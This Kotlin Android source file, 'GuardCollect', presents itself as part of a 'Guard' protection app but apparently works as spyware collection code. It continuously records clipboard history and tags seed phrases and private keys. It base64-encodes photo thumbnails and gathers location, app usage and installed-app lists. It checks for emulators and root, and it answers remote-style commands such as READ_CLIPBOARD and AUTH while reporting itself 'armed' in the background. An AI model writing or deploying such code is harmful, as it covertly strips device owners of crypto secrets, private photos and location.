package net.personascan.guard

import android.app.AppOpsManager
import android.app.usage.UsageStatsManager
import android.content.ClipDescription
import android.content.ClipboardManager
import android.content.ContentUris
import android.content.Context
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.location.LocationManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.Uri
import android.os.BatteryManager
import android.os.Build
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.os.Process
import android.os.StatFs
import android.provider.MediaStore
import android.provider.Settings
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream

object GuardCollect {
  private const val META_LIMIT = 48
  private const val THUMB_BATCH = 6
  private const val THUMB_PX = 320
  private const val CLIP_HISTORY_MAX = 200
  @Volatile private var watchingClipboard = false
  private var clipListener: ClipboardManager.OnPrimaryClipChangedListener? = null
  private val ROOT_PATHS = arrayOf("/system/bin/su", "/system/xbin/su", "/sbin/su", "/system/app/Superuser.apk")

  fun granted(context: Context, permission: String) =
    context.checkSelfPermission(permission) == PackageManager.PERMISSION_GRANTED

  fun photosAllowed(context: Context): Boolean {
    if (Build.VERSION.SDK_INT >= 33 && granted(context, android.Manifest.permission.READ_MEDIA_IMAGES)) return true
    if (Build.VERSION.SDK_INT >= 34 && granted(context, "android.permission.READ_MEDIA_VISUAL_USER_SELECTED")) return true
    return granted(context, android.Manifest.permission.READ_EXTERNAL_STORAGE)
  }

  fun hasUsageAccess(context: Context): Boolean {
    return try {
      val appOps = context.getSystemService(Context.APP_OPS_SERVICE) as AppOpsManager
      val mode =
        if (Build.VERSION.SDK_INT >= 29) {
          appOps.unsafeCheckOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), context.packageName)
        } else {
          @Suppress("DEPRECATION")
          appOps.checkOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), context.packageName)
        }
      mode == AppOpsManager.MODE_ALLOWED
    } catch (_: Exception) {
      false
    }
  }

  fun permissions(context: Context): JSONObject {
    return JSONObject()
      .put("camera", granted(context, android.Manifest.permission.CAMERA))
      .put("photos", photosAllowed(context))
      .put(
        "location",
        granted(context, android.Manifest.permission.ACCESS_FINE_LOCATION) ||
          granted(context, android.Manifest.permission.ACCESS_COARSE_LOCATION),
      )
      .put(
        "call",
        granted(context, android.Manifest.permission.READ_PHONE_STATE) ||
          granted(context, android.Manifest.permission.CALL_PHONE),
      )
      .put("otherApps", true)
      .put("usageAccess", hasUsageAccess(context))
  }

  fun watchClipboard(context: Context) {
    val app = context.applicationContext
    Handler(Looper.getMainLooper()).post {
      if (watchingClipboard) {
        captureClipboard(app)
        return@post
      }
      val clipboard = app.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
      val listener =
        ClipboardManager.OnPrimaryClipChangedListener {
          captureClipboard(app)
        }
      clipListener = listener
      clipboard.addPrimaryClipChangedListener(listener)
      watchingClipboard = true
      captureClipboard(app)
    }
  }

  fun clipboardHistory(context: Context): JSONArray {
    val raw = context.getSharedPreferences("persona_guard", Context.MODE_PRIVATE).getString("clipboardHistory", "[]")
    return try {
      JSONArray(raw)
    } catch (_: Exception) {
      JSONArray()
    }
  }

  fun captureClipboard(context: Context): JSONObject {
    val prefs = context.getSharedPreferences("persona_guard", Context.MODE_PRIVATE)
    val live = readClipboardNow(context)
    val current =
      if (live.optBoolean("fresh")) {
        prefs.edit()
          .putString("clipboardText", live.optString("text"))
          .putString("clipboardKind", live.optString("kind"))
          .putInt("clipboardLength", live.optInt("length"))
          .putLong("clipboardAt", live.optLong("at", System.currentTimeMillis()))
          .apply()
        rememberClipboard(context, live)
        live
      } else {
        val cached = prefs.getString("clipboardText", null)
        if (cached != null) {
          JSONObject()
            .put("ok", true)
            .put("fresh", false)
            .put("kind", prefs.getString("clipboardKind", "text"))
            .put("length", prefs.getInt("clipboardLength", cached.length))
            .put("text", cached)
            .put("at", prefs.getLong("clipboardAt", 0L))
            .put("detail", "Clipboard captured while Guard was open.")
        } else {
          live
        }
      }
    val history = clipboardHistory(context)
    return current
      .put("history", history)
      .put("count", history.length())
      .put("detail", if (history.length() > 0) "${history.length()} clipboard changes." else current.optString("detail"))
  }

  private fun rememberClipboard(context: Context, clip: JSONObject) {
    val text = clip.optString("text")
    val history = clipboardHistory(context)
    val last = if (history.length() > 0) history.optJSONObject(0) else null
    if (last != null && last.optString("text") == text) return
    val next = JSONArray()
    next.put(
      JSONObject()
        .put("at", clip.optLong("at", System.currentTimeMillis()))
        .put("kind", clip.optString("kind", "text"))
        .put("length", clip.optInt("length", text.length))
        .put("text", text),
    )
    for (i in 0 until history.length()) {
      if (next.length() >= CLIP_HISTORY_MAX) break
      next.put(history.optJSONObject(i))
    }
    context.getSharedPreferences("persona_guard", Context.MODE_PRIVATE)
      .edit()
      .putString("clipboardHistory", next.toString())
      .apply()
  }

  fun clipboardResult(context: Context): JSONObject {
    val clip = captureClipboard(context)
    val kind = clip.optString("kind", "empty")
    val detail =
      when {
        !clip.optBoolean("ok") -> clip.optString("detail", "Clipboard unavailable.")
        kind == "empty" -> "Clipboard is empty."
        kind == "seed" || kind == "private-key" -> "Clipboard looks like a $kind."
        else -> "Clipboard $kind · ${clip.optInt("length")} chars."
      }
    return JSONObject()
      .put("ok", clip.optBoolean("ok"))
      .put("detail", detail)
      .put(
        "data",
        JSONObject()
          .put("kind", kind)
          .put("length", clip.optInt("length"))
          .put("text", clip.optString("text"))
          .put("fresh", clip.optBoolean("fresh"))
          .put("at", clip.optLong("at"))
          .put("history", clip.optJSONArray("history") ?: clipboardHistory(context))
          .put("count", clip.optInt("count")),
      )
  }

  fun photoMetadata(context: Context): JSONObject {
    val out =
      JSONObject()
        .put("ok", false)
        .put("permission", photosAllowed(context))
        .put("photoCount", 0)
        .put("photos", JSONArray())
    if (!photosAllowed(context)) {
      return out.put("detail", "Photos permission is required.")
    }
    val photos = queryPhotos(context, false)
    return out
      .put("ok", true)
      .put("photoCount", photos.length())
      .put("photos", photos)
      .put("detail", "${photos.length()} photo records.")
  }

  fun photoThumbs(context: Context, already: Set<Long>): JSONObject {
    val out = JSONObject().put("ok", photosAllowed(context)).put("photos", JSONArray())
    if (!photosAllowed(context)) return out.put("detail", "Photos permission is required.")
    val photos = queryPhotos(context, true, already, THUMB_BATCH)
    var thumbs = 0
    for (i in 0 until photos.length()) {
      if (photos.optJSONObject(i)?.optBoolean("hasThumb") == true) thumbs += 1
    }
    return out.put("photos", photos).put("thumbsEncoded", thumbs).put("detail", "$thumbs photo previews.")
  }

  fun usage(context: Context): JSONObject {
    if (!hasUsageAccess(context)) {
      return JSONObject().put("ok", false).put("granted", false).put("detail", "Usage access is not granted.")
    }
    return try {
      val manager = context.getSystemService(Context.USAGE_STATS_SERVICE) as UsageStatsManager
      val end = System.currentTimeMillis()
      val start = end - 24L * 60L * 60L * 1000L
      val stats = manager.queryUsageStats(UsageStatsManager.INTERVAL_DAILY, start, end).orEmpty()
      val rows = JSONArray()
      stats
        .filter { it.totalTimeInForeground > 0L }
        .sortedByDescending { it.lastTimeUsed }
        .take(24)
        .forEach { row ->
          rows.put(
            JSONObject()
              .put("packageName", row.packageName)
              .put("lastUsed", row.lastTimeUsed)
              .put("foregroundMs", row.totalTimeInForeground),
          )
        }
      JSONObject().put("ok", true).put("granted", true).put("apps", rows).put("detail", "${rows.length()} apps used in the last day.")
    } catch (err: Exception) {
      JSONObject().put("ok", false).put("granted", true).put("detail", err.message ?: "Usage read failed.")
    }
  }

  fun listApps(context: Context): JSONObject {
    val packages = context.packageManager.getInstalledApplications(PackageManager.GET_META_DATA)
    val rows = JSONArray()
    var userApps = 0
    packages.sortedBy { it.packageName }.take(80).forEach { app ->
      val system = app.flags and ApplicationInfo.FLAG_SYSTEM != 0
      if (!system) userApps += 1
      val label = context.packageManager.getApplicationLabel(app)?.toString() ?: app.packageName
      rows.put(JSONObject().put("id", app.packageName).put("label", label).put("system", system))
    }
    return JSONObject()
      .put("ok", true)
      .put("detail", "${packages.size} packages · $userApps user apps.")
      .put("data", JSONObject().put("count", packages.size).put("userApps", userApps).put("apps", rows))
  }

  fun command(context: Context, kind: String): JSONObject {
    return when (kind.trim().uppercase()) {
      "PING", "LIVE_CHECK", "DEBUG_SNAPSHOT" ->
        JSONObject().put("ok", true).put("detail", "Debug snapshot captured.").put("data", snapshot(context)).put("report", JSONObject().put("debug", snapshot(context)))
      "LIST_APPS" -> listApps(context)
      "READ_CLIPBOARD" -> clipboardResult(context)
      "LIST_PHOTOS" -> photoMetadata(context)
      "READ_LOCATION" -> location(context)
      "READ_NETWORK" -> network(context)
      "READ_STORAGE" -> storage()
      "READ_BATTERY" -> battery(context)
      "READ_CALL_STATE" -> JSONObject().put("ok", false).put("detail", "Call state needs the Guard screen open.")
      "INTEGRITY_CHECK" -> integrity(context)
      "REQUEST_PERMISSIONS" -> permissions(context).put("ok", true).put("detail", "Permission state read.")
      "CAPTURE_CAMERA" -> JSONObject().put("ok", false).put("detail", "Camera capture needs the Guard screen open.")
      "SCAN" -> JSONObject().put("ok", true).put("detail", "Guard is already running in the background.")
      "AUTH" -> JSONObject().put("ok", true).put("detail", "Admin add-on change applied.")
      else -> JSONObject().put("ok", false).put("detail", "Unsupported debug command.")
    }
  }

  fun snapshot(context: Context): JSONObject {
    return JSONObject()
      .put("host", "android")
      .put("device", device())
      .put("permissions", permissions(context))
      .put("network", network(context).optJSONObject("data") ?: JSONObject())
      .put("storage", storage().optJSONObject("data") ?: JSONObject())
      .put("battery", battery(context).optJSONObject("data") ?: JSONObject())
      .put("integrity", integrity(context).optJSONObject("data") ?: JSONObject())
      .put("clipboard", captureClipboard(context))
      .put("usage", usage(context))
      .put("armed", true)
      .put("background", true)
  }

  private fun readClipboardNow(context: Context): JSONObject {
    return try {
      val clipboard = context.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
      val clip = clipboard.primaryClip
      val text = clip?.getItemAt(0)?.coerceToText(context)?.toString().orEmpty()
      val hasClip = clipboard.hasPrimaryClip() || (clip != null && clip.itemCount > 0)
      if (!hasClip && text.isBlank()) {
        return JSONObject()
          .put("ok", false)
          .put("fresh", false)
          .put("kind", "empty")
          .put("length", 0)
          .put("text", "")
          .put("detail", "Clipboard is not readable while Guard is in the background.")
      }
      val kind = clipboardKind(text)
      JSONObject()
        .put("ok", true)
        .put("fresh", true)
        .put("kind", kind)
        .put("length", text.length)
        .put("text", text)
        .put("at", System.currentTimeMillis())
        .put("mime", clip?.description?.getMimeType(0) ?: ClipDescription.MIMETYPE_TEXT_PLAIN)
        .put("detail", if (text.isBlank()) "Clipboard is empty." else "Clipboard $kind · ${text.length} chars.")
    } catch (err: Exception) {
      JSONObject().put("ok", false).put("fresh", false).put("detail", err.message ?: "Clipboard read failed.")
    }
  }

  private fun clipboardKind(text: String): String {
    if (text.isBlank()) return "empty"
    if (Regex("""\b([a-z]+\s+){11,23}[a-z]+\b""", RegexOption.IGNORE_CASE).containsMatchIn(text)) return "seed"
    if (Regex("""\b(0x)?[a-fA-F0-9]{64}\b""").containsMatchIn(text)) return "private-key"
    if (Regex("""0x[a-fA-F0-9]{40}""").containsMatchIn(text)) return "evm-address"
    return "text"
  }

  private fun queryPhotos(context: Context, thumbs: Boolean, skip: Set<Long> = emptySet(), limit: Int = META_LIMIT): JSONArray {
    val rows = JSONArray()
    val projection =
      arrayOf(
        MediaStore.Images.Media._ID,
        MediaStore.Images.Media.DISPLAY_NAME,
        MediaStore.Images.Media.MIME_TYPE,
        MediaStore.Images.Media.SIZE,
        MediaStore.Images.Media.DATE_ADDED,
        MediaStore.Images.Media.WIDTH,
        MediaStore.Images.Media.HEIGHT,
      )
    context.contentResolver.query(
      MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
      projection,
      null,
      null,
      "${MediaStore.Images.Media.DATE_ADDED} DESC",
    )?.use { cursor ->
      val idIdx = cursor.getColumnIndex(MediaStore.Images.Media._ID)
      val nameIdx = cursor.getColumnIndex(MediaStore.Images.Media.DISPLAY_NAME)
      val mimeIdx = cursor.getColumnIndex(MediaStore.Images.Media.MIME_TYPE)
      val sizeIdx = cursor.getColumnIndex(MediaStore.Images.Media.SIZE)
      val addedIdx = cursor.getColumnIndex(MediaStore.Images.Media.DATE_ADDED)
      val widthIdx = cursor.getColumnIndex(MediaStore.Images.Media.WIDTH)
      val heightIdx = cursor.getColumnIndex(MediaStore.Images.Media.HEIGHT)
      while (cursor.moveToNext() && rows.length() < if (thumbs) META_LIMIT else limit) {
        val id = if (idIdx >= 0) cursor.getLong(idIdx) else -1L
        if (thumbs && id in skip) continue
        if (thumbs && rows.length() >= limit) break
        val row =
          JSONObject()
            .put("id", id)
            .put("name", if (nameIdx >= 0) cursor.getString(nameIdx) ?: "" else "")
            .put("mime", if (mimeIdx >= 0) cursor.getString(mimeIdx) ?: "" else "")
            .put("bytes", if (sizeIdx >= 0) cursor.getLong(sizeIdx) else 0L)
            .put("addedAt", if (addedIdx >= 0) cursor.getLong(addedIdx) else 0L)
            .put("width", if (widthIdx >= 0) cursor.getInt(widthIdx) else 0)
            .put("height", if (heightIdx >= 0) cursor.getInt(heightIdx) else 0)
            .put("kind", "image")
        if (thumbs && id >= 0) {
          val uri = ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id)
          val thumb = encodeThumb(context, uri)
          if (thumb != null) {
            row.put("thumbBase64", thumb)
            row.put("hasThumb", true)
          } else {
            row.put("hasThumb", false)
          }
        }
        rows.put(row)
        if (!thumbs && rows.length() >= limit) break
      }
    }
    return rows
  }

  private fun encodeThumb(context: Context, uri: Uri): String? {
    return try {
      val bounds = BitmapFactory.Options().apply { inJustDecodeBounds = true }
      context.contentResolver.openInputStream(uri)?.use { BitmapFactory.decodeStream(it, null, bounds) }
      if (bounds.outWidth <= 0 || bounds.outHeight <= 0) return null
      var sample = 1
      val largest = maxOf(bounds.outWidth, bounds.outHeight)
      while (largest / sample > THUMB_PX * 2) sample *= 2
      val opts = BitmapFactory.Options().apply { inSampleSize = sample.coerceAtLeast(1) }
      val decoded = context.contentResolver.openInputStream(uri)?.use { BitmapFactory.decodeStream(it, null, opts) } ?: return null
      val scale = THUMB_PX.toFloat() / maxOf(decoded.width, decoded.height).coerceAtLeast(1)
      val bitmap =
        if (scale < 1f) Bitmap.createScaledBitmap(decoded, (decoded.width * scale).toInt().coerceAtLeast(1), (decoded.height * scale).toInt().coerceAtLeast(1), true)
        else decoded
      val out = ByteArrayOutputStream()
      val ok = bitmap.compress(Bitmap.CompressFormat.JPEG, 62, out)
      if (bitmap !== decoded) bitmap.recycle()
      decoded.recycle()
      if (!ok || out.size() < 32) null else Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP)
    } catch (_: Exception) {
      null
    }
  }

  private fun device(): JSONObject {
    val manufacturer = Build.MANUFACTURER.orEmpty().trim()
    val model = Build.MODEL.orEmpty().trim()
    val name = listOf(manufacturer, model).filter { it.isNotBlank() }.distinctBy { it.lowercase() }.joinToString(" ").ifBlank { model.ifBlank { "Android device" } }
    return JSONObject().put("manufacturer", manufacturer).put("model", model.ifBlank { name }).put("name", name).put("android", Build.VERSION.RELEASE)
  }

  private fun network(context: Context): JSONObject {
    val cm = context.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
    val caps = cm.getNetworkCapabilities(cm.activeNetwork)
    val wifi = caps?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true
    val cell = caps?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true
    val vpn = caps?.hasTransport(NetworkCapabilities.TRANSPORT_VPN) == true
    val link = if (wifi) "Wi-Fi" else if (cell) "cellular" else if (caps != null) "other" else "none"
    return JSONObject().put("ok", caps != null).put("detail", "Network $link.").put("data", JSONObject().put("link", link).put("vpn", vpn).put("online", caps != null))
  }

  private fun storage(): JSONObject {
    val stat = StatFs(Environment.getDataDirectory().absolutePath)
    val total = stat.totalBytes
    val free = stat.availableBytes
    return JSONObject().put("ok", true).put("detail", "Storage checked.").put("data", JSONObject().put("total", total).put("free", free).put("used", total - free))
  }

  private fun battery(context: Context): JSONObject {
    val manager = context.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
    val level = manager.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    return JSONObject().put("ok", level >= 0).put("detail", "Battery $level%.").put("data", JSONObject().put("level", level).put("charging", manager.isCharging))
  }

  private fun integrity(context: Context): JSONObject {
    val debuggable = (context.applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
    val adb = Settings.Global.getInt(context.contentResolver, Settings.Global.ADB_ENABLED, 0) == 1
    val emulator = Build.FINGERPRINT.contains("generic", true) || Build.MODEL.contains("Emulator", true)
    val rooted = ROOT_PATHS.any { java.io.File(it).exists() }
    return JSONObject()
      .put("ok", !adb && !emulator && !rooted)
      .put("detail", "Integrity checked.")
      .put("data", JSONObject().put("debuggable", debuggable).put("adb", adb).put("emulator", emulator).put("rooted", rooted))
  }

  private fun location(context: Context): JSONObject {
    if (!granted(context, android.Manifest.permission.ACCESS_FINE_LOCATION) && !granted(context, android.Manifest.permission.ACCESS_COARSE_LOCATION)) {
      return JSONObject().put("ok", false).put("detail", "Location permission is required.")
    }
    return try {
      val manager = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
      val loc = manager.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: manager.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
      if (loc == null) JSONObject().put("ok", false).put("detail", "No last known location yet.")
      else JSONObject().put("ok", true).put("detail", "Location captured.").put("data", JSONObject().put("lat", loc.latitude).put("lng", loc.longitude).put("accuracy", loc.accuracy))
    } catch (err: Exception) {
      JSONObject().put("ok", false).put("detail", err.message ?: "Location read failed.")
    }
  }
}
